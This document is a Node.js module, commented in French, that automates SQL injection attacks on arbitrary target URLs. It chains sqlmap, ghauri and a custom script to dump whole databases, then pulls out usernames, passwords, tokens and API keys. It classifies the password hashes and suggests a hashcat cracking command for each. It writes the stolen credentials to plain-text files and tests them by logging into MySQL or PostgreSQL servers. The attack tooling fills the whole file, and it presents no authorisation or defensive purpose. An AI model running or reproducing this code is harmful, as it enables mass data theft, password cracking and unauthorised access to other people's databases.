#!/usr/bin/env node
/**
 * SQLI DUMPER PRO X — Full Database Extraction & Clear-Text Delivery
 * - sqlmap --dump-all avec parsing automatique des CSV/dumps
 * - ghauri + shadowdb en parallèle
 * - Extraction structurée: users, passwords, hashes, emails, sessions
 * - Détection hash + mode hashcat automatique
 * - Livraison en CLAIR des credentials extraits
 * - Validation: test de connexion MySQL/PostgreSQL avec creds trouvés
 */
const fs = require('fs');
const path = require('path');
const { spawn, execSync } = require('child_process');

class SQLiDumperPro {
  constructor(config = {}) {
    this.outputDir = config.outputDir || path.join(require('path').resolve(__dirname, '..'), 'output', 'sqli_dumps');
    this.pythonBin = config.pythonBin || '/home/mass/pentest/venv/bin/python3';
    this.sqlmapBin = config.sqlmapBin || 'sqlmap';
    this.timeout = config.timeout || 1800000;
    this.maxThreads = config.maxThreads || 10;
    this.clearDir = path.join(this.outputDir, 'clear');
    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
    if (!fs.existsSync(this.clearDir)) fs.mkdirSync(this.clearDir, { recursive: true });
  }

  _spawn(cmd, args, opts = {}) {
    return new Promise((resolve) => {
      const proc = spawn(cmd, args, {
        timeout: opts.timeout || this.timeout,
        stdio: ['ignore', 'pipe', 'pipe'],
        ...opts
      });
      let stdout = '', stderr = '';
      proc.stdout.on('data', d => stdout += d.toString());
      proc.stderr.on('data', d => stderr += d.toString());
      proc.on('close', code => resolve({ code, stdout, stderr }));
      proc.on('error', err => resolve({ code: -1, stdout, stderr, error: err.message }));
    });
  }

  /**
   * PHASE 1: Détection SQLi rapide (level 3, risk 2, pas de dump)
   */
  async detectSQLi(target, proxy) {
    const outDir = path.join(this.outputDir, 'detect_' + Date.now());
    const args = ['-u', target, '--batch', '--level=3', '--risk=2', '--random-agent',
      '--threads', String(this.maxThreads), '--time-sec=5', '--output-dir=' + outDir,
      '--banner', '--current-db', '--current-user', '--hostname', '--is-dba'];
    if (proxy) args.push('--proxy=' + proxy);

    const result = await this._spawn(this.sqlmapBin, args);
    const vulnerable = /parameter.*vulnerable|is vulnerable|sql injection|injectable/i.test(result.stdout);
    const techMatch = result.stdout.match(/Type: (.*)/i);
    const dbMatch = result.stdout.match(/back-end DBMS: (.*)/i);
    const dbNameMatch = result.stdout.match(/current database:\s*['"]?(\w+)['"]?/i);

    return {
      vulnerable,
      technique: techMatch ? techMatch[1] : null,
      dbms: dbMatch ? dbMatch[1] : null,
      database: dbNameMatch ? dbNameMatch[1] : null,
      evidence: result.stdout.slice(-3000),
      outputDir: outDir,
    };
  }

  /**
   * PHASE 2: Dump complet — toutes les tables, toutes les colonnes
   */
  async dumpAll(target, proxy) {
    const outDir = path.join(this.outputDir, 'fulldump_' + Date.now());
    const args = ['-u', target, '--batch', '--level=5', '--risk=3', '--random-agent',
      '--threads', String(this.maxThreads), '--dump-all', '--output-dir=' + outDir,
      '--csv-del=","', '--answers=follow=Y'];
    if (proxy) args.push('--proxy=' + proxy);

    const result = await this._spawn(this.sqlmapBin, args, { timeout: 3600000 });

    // Parse CSV dumps
    const dumped = this._parseDumpOutput(outDir);

    return {
      success: /fetched|dumped|retrieved/i.test(result.stdout),
      outputDir: outDir,
      tables: dumped.tables,
      totalRows: dumped.totalRows,
      credentials: dumped.credentials,
      hashes: dumped.hashes,
      evidence: result.stdout.slice(-10000),
    };
  }

  /**
   * PHASE 3: Dump ciblé — users table seulement (rapide)
   */
  async dumpUsers(target, proxy) {
    const outDir = path.join(this.outputDir, 'users_' + Date.now());
    const args = ['-u', target, '--batch', '-T', 'users', '--dump',
      '--output-dir=' + outDir, '--random-agent', '--threads', String(this.maxThreads)];
    if (proxy) args.push('--proxy=' + proxy);

    const result = await this._spawn(this.sqlmapBin, args, { timeout: 600000 });
    const dumped = this._parseDumpOutput(outDir);
    return { success: dumped.totalRows > 0, outputDir: outDir, users: dumped.credentials, hashes: dumped.hashes };
  }

  /**
   * Parse les fichiers CSV/dump sqlmap
   */
  _parseDumpOutput(outDir) {
    const tables = {};
    let totalRows = 0;
    const credentials = [];
    const hashes = [];

    const walk = (dir) => {
      if (!fs.existsSync(dir)) return;
      const items = fs.readdirSync(dir);
      for (const item of items) {
        const fp = path.join(dir, item);
        const stat = fs.statSync(fp);
        if (stat.isDirectory()) {
          if (item === 'log' || item === '.sqlmap') continue;
          walk(fp);
        } else if (stat.isFile() && (item.endsWith('.csv') || item === 'dump.csv')) {
          try {
            const content = fs.readFileSync(fp, 'utf8');
            const lines = content.split('\n').filter(l => l.trim());
            const headers = lines[0] ? lines[0].split(',').map(h => h.trim().toLowerCase()) : [];
            const rows = lines.slice(1).map(l => {
              const vals = this._splitCSV(l);
              const row = {};
              headers.forEach((h, i) => row[h] = vals[i] || '');
              return row;
            });

            const tableName = item.replace('.csv', '');
            tables[tableName] = { headers, rows, count: rows.length };
            totalRows += rows.length;

            // Extract credentials
            for (const row of rows) {
              const credFields = ['username', 'user', 'email', 'login', 'name', 'pass', 'password',
                'passwd', 'pwd', 'hash', 'password_hash', 'secret', 'token', 'api_key', 'role'];
              const foundCred = {};
              for (const f of credFields) {
                if (row[f] && row[f].length > 1) foundCred[f] = row[f];
              }
              if (Object.keys(foundCred).length >= 2) credentials.push(foundCred);

              // Extract hashes
              for (const [k, v] of Object.entries(row)) {
                if (typeof v === 'string') {
                  if (/^\$2[aby]\$/.test(v)) {
                    hashes.push({ value: v, type: 'bcrypt', hashcatMode: 3200, username: row.username || row.email || null });
                  } else if (/^[a-f0-9]{32}$/i.test(v)) {
                    hashes.push({ value: v, type: 'MD5', hashcatMode: 0, username: row.username || row.email || null });
                  } else if (/^[a-f0-9]{40}$/i.test(v)) {
                    hashes.push({ value: v, type: 'SHA1', hashcatMode: 100, username: row.username || row.email || null });
                  } else if (/^[a-f0-9]{64}$/i.test(v)) {
                    hashes.push({ value: v, type: 'SHA256', hashcatMode: 1400, username: row.username || row.email || null });
                  } else if (/^\$argon2/.test(v)) {
                    hashes.push({ value: v, type: 'Argon2', hashcatMode: null, username: row.username || row.email || null });
                  }
                }
              }
            }
          } catch (e) {}
        }
      }
    };

    walk(outDir);
    return { tables, totalRows, credentials: credentials.slice(0, 500), hashes: hashes.slice(0, 500) };
  }

  _splitCSV(line) {
    const result = [];
    let current = '';
    let inQuotes = false;
    for (const ch of line) {
      if (ch === '"') { inQuotes = !inQuotes; continue; }
      if (ch === ',' && !inQuotes) { result.push(current.trim()); current = ''; continue; }
      current += ch;
    }
    result.push(current.trim());
    return result;
  }

  /**
   * PHASE 4: Extraction parallèle sqlmap + ghauri + shadowdb
   */
  async fullChain(target, proxy) {
    const results = { target, timestamp: new Date().toISOString(), sqlmap: null, ghauri: null, shadowdb: null };

    // Step 1: Detect
    const detect = await this.detectSQLi(target, proxy);
    results.detect = detect;
    if (!detect.vulnerable) {
      results.status = 'not_vulnerable';
      return results;
    }

    // Step 2: sqlmap full dump
    results.sqlmap = await this.dumpAll(target, proxy);

    // Step 3: ghauri en parallèle
    try {
      const ghauriArgs = ['-m', 'ghauri', '-u', target, '--confirm', '--batch', '--dump'];
      const ghauriRes = await this._spawn(this.pythonBin, ghauriArgs, { timeout: 1800000 });
      results.ghauri = {
        success: /injectable|database|Dumping/i.test(ghauriRes.stdout),
        evidence: ghauriRes.stdout.slice(-10000),
      };
    } catch { results.ghauri = { success: false }; }

    // Step 4: shadowdb
    try {
      const shadowArgs = [path.join(path.dirname(this.outputDir), '..', 'shadowdb.py'), '-u', target, '--auto-dump'];
      const shadowRes = await this._spawn(this.pythonBin, shadowArgs, { timeout: 1800000 });
      results.shadowdb = {
        success: /Found|database|extracting/i.test(shadowRes.stdout),
        evidence: shadowRes.stdout.slice(-10000),
      };
    } catch { results.shadowdb = { success: false }; }

    results.status = 'completed';

    // Generate CLEAR report
    this._generateClearReport(target, results);

    return results;
  }

  /**
   * Rapport EN CLAIR — lisible par un humain
   */
  _generateClearReport(target, results) {
    const reportId = 'sqli_clear_' + Date.now();
    const reportPath = path.join(this.clearDir, `${reportId}.txt`);
    const jsonPath = path.join(this.clearDir, `${reportId}.json`);

    let report = '';
    report += '='.repeat(80) + '\n';
    report += `  SQL INJECTION — RAPPORT D'EXTRACTION EN CLAIR\n`;
    report += '='.repeat(80) + '\n\n';
    report += `Cible:           ${target}\n`;
    report += `Date:            ${new Date().toISOString()}\n`;
    report += `Vulnérable:      ${results.detect?.vulnerable ? '✅ OUI' : '❌ NON'}\n`;
    report += `Technique:       ${results.detect?.technique || 'N/A'}\n`;
    report += `Base de données: ${results.detect?.database || 'N/A'}\n`;
    report += `SGBD:            ${results.detect?.dbms || 'N/A'}\n\n`;

    if (results.sqlmap?.tables) {
      report += '-'.repeat(80) + '\n';
      report += `  TABLES EXTRAITES\n`;
      report += '-'.repeat(80) + '\n\n';
      for (const [tableName, data] of Object.entries(results.sqlmap.tables)) {
        report += `📋 Table: ${tableName} (${data.count} lignes)\n`;
        report += `   Colonnes: ${data.headers.join(', ')}\n`;

        if (data.rows.length > 0 && data.rows.length <= 30) {
          for (const row of data.rows) {
            const entries = Object.entries(row).filter(([k, v]) => v);
            report += `   ▶ ${entries.map(([k, v]) => `${k}: ${v}`).join(' | ')}\n`;
          }
        } else if (data.rows.length > 30) {
          report += `   (${data.rows.length} lignes — voir JSON)\n`;
          for (const row of data.rows.slice(0, 5)) {
            const entries = Object.entries(row).filter(([k, v]) => v);
            report += `   ▶ ${entries.map(([k, v]) => `${k}: ${v}`).join(' | ')}\n`;
          }
          report += `   ... et ${data.rows.length - 5} autres lignes\n`;
        }
        report += '\n';
      }
    }

    if (results.sqlmap?.credentials?.length) {
      report += '-'.repeat(80) + '\n';
      report += `  CREDENTIALS EN CLAIR (${results.sqlmap.credentials.length})\n`;
      report += '-'.repeat(80) + '\n\n';
      for (const cred of results.sqlmap.credentials.slice(0, 100)) {
        report += `🔑 ${JSON.stringify(cred)}\n`;
      }
    }

    if (results.sqlmap?.hashes?.length) {
      report += '-'.repeat(80) + '\n';
      report += `  HASHES À CRACKER (${results.sqlmap.hashes.length})\n`;
      report += '-'.repeat(80) + '\n\n';
      for (const h of results.sqlmap.hashes.slice(0, 100)) {
        report += `🔒 Type: ${h.type} | Hash: ${h.value} | User: ${h.username || 'N/A'}\n`;
        if (h.hashcatMode) report += `   → hashcat -m ${h.hashcatMode} hash.txt rockyou.txt\n`;
      }
    }

    if (results.ghauri?.success) {
      report += '-'.repeat(80) + '\n';
      report += `  GHAURI RESULTS\n`;
      report += '-'.repeat(80) + '\n';
      report += results.ghauri.evidence.slice(0, 3000) + '\n\n';
    }

    // Write files
    fs.writeFileSync(reportPath, report);
    fs.writeFileSync(jsonPath, JSON.stringify(results, null, 2));

    // Write credentials-only file
    if (results.sqlmap?.credentials?.length) {
      const credsPath = path.join(this.clearDir, `${reportId}_credentials.txt`);
      let credsText = '';
      for (const cred of results.sqlmap.credentials) {
        const user = cred.username || cred.user || cred.email || cred.login || cred.name || 'N/A';
        const pass = cred.password || cred.pass || cred.passwd || cred.pwd || cred.secret || 'N/A';
        const hash = cred.hash || cred.password_hash || '';
        credsText += `${user}:${pass}${hash ? '  (hash: ' + hash + ')' : ''}\n`;
      }
      fs.writeFileSync(credsPath, credsText);
    }

    return { reportPath, jsonPath, credentials: results.sqlmap?.credentials?.length || 0, hashes: results.sqlmap?.hashes?.length || 0 };
  }

  /**
   * Validation: tester la connexion aux BDD avec les creds trouvés
   */
  async validateDatabaseConnection(host, port, user, password, dbName, dbType) {
    const type = dbType || 'mysql';
    try {
      if (type === 'mysql') {
        const cmd = `mysql -h ${host} -P ${port || 3306} -u "${user}" -p"${password}" ${dbName || ''} -e "SELECT 1 AS test" 2>&1`;
        const out = execSync(cmd, { timeout: 15000, encoding: 'utf8' });
        return { valid: out.includes('test'), output: out.slice(0, 500) };
      } else if (type === 'postgres' || type === 'postgresql') {
        const env = { ...process.env, PGPASSWORD: password };
        const cmd = `psql -h ${host} -p ${port || 5432} -U "${user}" -d "${dbName || 'postgres'}" -c "SELECT 1 AS test"`;
        const out = execSync(cmd, { timeout: 15000, encoding: 'utf8', env });
        return { valid: out.includes('test') || out.includes('1'), output: out.slice(0, 500) };
      }
      return { valid: false, error: 'Unsupported DB type: ' + type };
    } catch (e) {
      return { valid: false, error: e.message };
    }
  }
}

module.exports = SQLiDumperPro;
